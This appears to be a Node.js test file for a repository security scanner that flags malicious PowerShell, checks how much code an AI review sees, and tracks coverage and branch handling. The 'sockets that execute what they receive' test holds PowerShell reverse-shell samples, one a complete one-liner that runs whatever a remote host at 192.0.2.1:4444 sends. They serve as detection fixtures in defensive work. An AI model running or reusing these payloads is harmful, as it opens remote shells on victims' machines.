import assert from "node:assert/strict";
import { createRequire } from "node:module";
import test from "node:test";

const { buildCodeContext, runPatternChecks } = createRequire(import.meta.url)(
  "./security-scan.cjs",
);

const malicious = (content) =>
  runPatternChecks([{ path: "script.ps1", content }]).checks
    .noMaliciousPatterns;

test("port and TLS checks are not flagged as backdoors", () => {
  assert.equal(
    malicious(`$Client = New-Object System.Net.Sockets.TcpClient
$Async = $Client.BeginConnect($ComputerName, 443, $null, $null)
$Client.EndConnect($Async)
$Client.Close()`).passed,
    true,
  );
  assert.equal(
    malicious(`$tcp = New-Object Net.Sockets.TcpClient("example.com", 443)
$ssl = New-Object Net.Security.SslStream($tcp.GetStream())
$ssl.AuthenticateAsClient("example.com")`).passed,
    true,
  );
});

test("unrelated reads and script blocks elsewhere in the file are not flagged", () => {
  const gap = "\n# other code".repeat(70);
  assert.equal(
    malicious(`$Client = New-Object System.Net.Sockets.TcpClient
$Client.Close()${gap}
$Module = New-Module -ScriptBlock ([scriptblock]::Create($Code))
$Content = $Reader.ReadToEnd()`).passed,
    true,
  );
});

test("sockets that execute what they receive are flagged", () => {
  const shells = [
    "$client = New-Object System.Net.Sockets.TCPClient('192.0.2.1',4444)",
    "$c = New-Object Net.Sockets.TCPClient('192.0.2.1',4444)",
    "$c = [System.Net.Sockets.TcpClient]::new('192.0.2.1',4444)",
  ].map(
    (connect) => `${connect}
$i = $stream.Read($bytes, 0, $bytes.Length)
$out = iex $data`,
  );
  shells.push(
    "$client = New-Object System.Net.Sockets.TCPClient('192.0.2.1',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i);$out = (iex $data 2>&1 | Out-String)}",
  );
  for (const shell of shells) {
    const check = malicious(shell);
    assert.equal(check.passed, false, shell);
    assert.match(check.reason, /Socket-based backdoor.*lines: 1/);
  }
});

test("AI context always contains code and respects the limit", () => {
  const files = [
    { path: "big.ps1", content: "a".repeat(50) },
    { path: "next.ps1", content: "b".repeat(50) },
  ];
  const oversized = buildCodeContext(files, 40);
  assert.ok(oversized.includes("big.ps1 (truncated)"));
  assert.ok(oversized.includes("a".repeat(40)));
  assert.ok(!oversized.includes("a".repeat(41)));
  assert.ok(!oversized.includes("next.ps1"));

  const partial = buildCodeContext(files, 60);
  assert.ok(partial.includes("a".repeat(50)));
  assert.ok(partial.includes("next.ps1 (truncated)"));
  assert.ok(partial.includes("b".repeat(10)));
  assert.ok(!partial.includes("b".repeat(11)));
});

test("coverage distinguishes sampled, failed and complete security reviews", async (t) => {
  const { performSecurityScan, fetchRepoFiles } = createRequire(import.meta.url)("./security-scan.cjs");
  const { getApiSecurityStatus, isVerified } = await import("../src/lib/tools.ts");
  const repoUrl = "https://github.com/example/example";
  const tree = [{ path: "a.ps1", type: "blob" }, { path: "b.ps1", type: "blob" }];
  t.mock.method(globalThis, "fetch", async (url) => {
    if (url.includes("/git/trees/")) return Response.json({ tree });
    if (url.includes("raw.githubusercontent.com")) return new Response("Write-Output 1");
    return Response.json({ default_branch: "main" });
  });
  const sample = await fetchRepoFiles(repoUrl, { maxFiles: 1 });
  assert.equal(sample.filesFound, 2);
  assert.equal(sample.files.length, 1);
  const securityCheck = await performSecurityScan(repoUrl, "Example");
  const tool = { repoUrl, securityCheck };
  assert.equal(securityCheck.coverage.aiStatus, "skipped");
  assert.equal(getApiSecurityStatus(tool), "partial");
  const coverage = securityCheck.coverage;
  for (const aiStatus of ["failed", "truncated", "skipped"]) {
    coverage.aiStatus = aiStatus;
    assert.equal(isVerified(tool), false);
  }
  coverage.aiStatus = "completed";
  assert.equal(isVerified(tool), true);
  coverage.filesFound++;
  assert.equal(isVerified(tool), false);
  coverage.filesFound--;
  coverage.treeTruncated = true;
  assert.equal(isVerified(tool), false);
  delete securityCheck.coverage;
  assert.equal(isVerified(tool), false);
  securityCheck.status = "scan_error";
  assert.equal(getApiSecurityStatus(tool), "pending");
});

test("incomplete downloads keep the original branch and count omitted sources", async (t) => {
  const { performSecurityScan } = createRequire(import.meta.url)("./security-scan.cjs");
  t.mock.method(globalThis, "fetch", async (url) => {
    if (url.includes("/git/trees/")) return Response.json({
      truncated: true,
      tree: [{ type: "blob", path: "source.ps1" }, { type: "blob", path: "large.ts", size: 600000 }],
    });
    if (url.includes("raw.githubusercontent.com")) return new Response("", { status: 503 });
    return Response.json({ default_branch: "stable" });
  });
  const result = await performSecurityScan("https://github.com/example/example", "Example");
  assert.equal(result.status, "scan_error");
  assert.equal(result.branch, "stable");
  assert.deepEqual(result.coverage, { filesFound: 2, treeTruncated: true, aiStatus: "skipped" });
});

test("an unavailable default branch cannot be verified using another branch", async (t) => {
  const { performSecurityScan } = createRequire(import.meta.url)("./security-scan.cjs");
  const branches = [];
  t.mock.method(globalThis, "fetch", async (url) => {
    if (!url.includes("/git/trees/")) return Response.json({ default_branch: "stable" });
    branches.push(new URL(url).pathname.split("/").at(-1));
    return new Response("", { status: 503 });
  });
  const result = await performSecurityScan("https://github.com/example/example", "Example");
  assert.equal(result.status, "scan_error");
  assert.deepEqual(branches, ["stable"]);
});
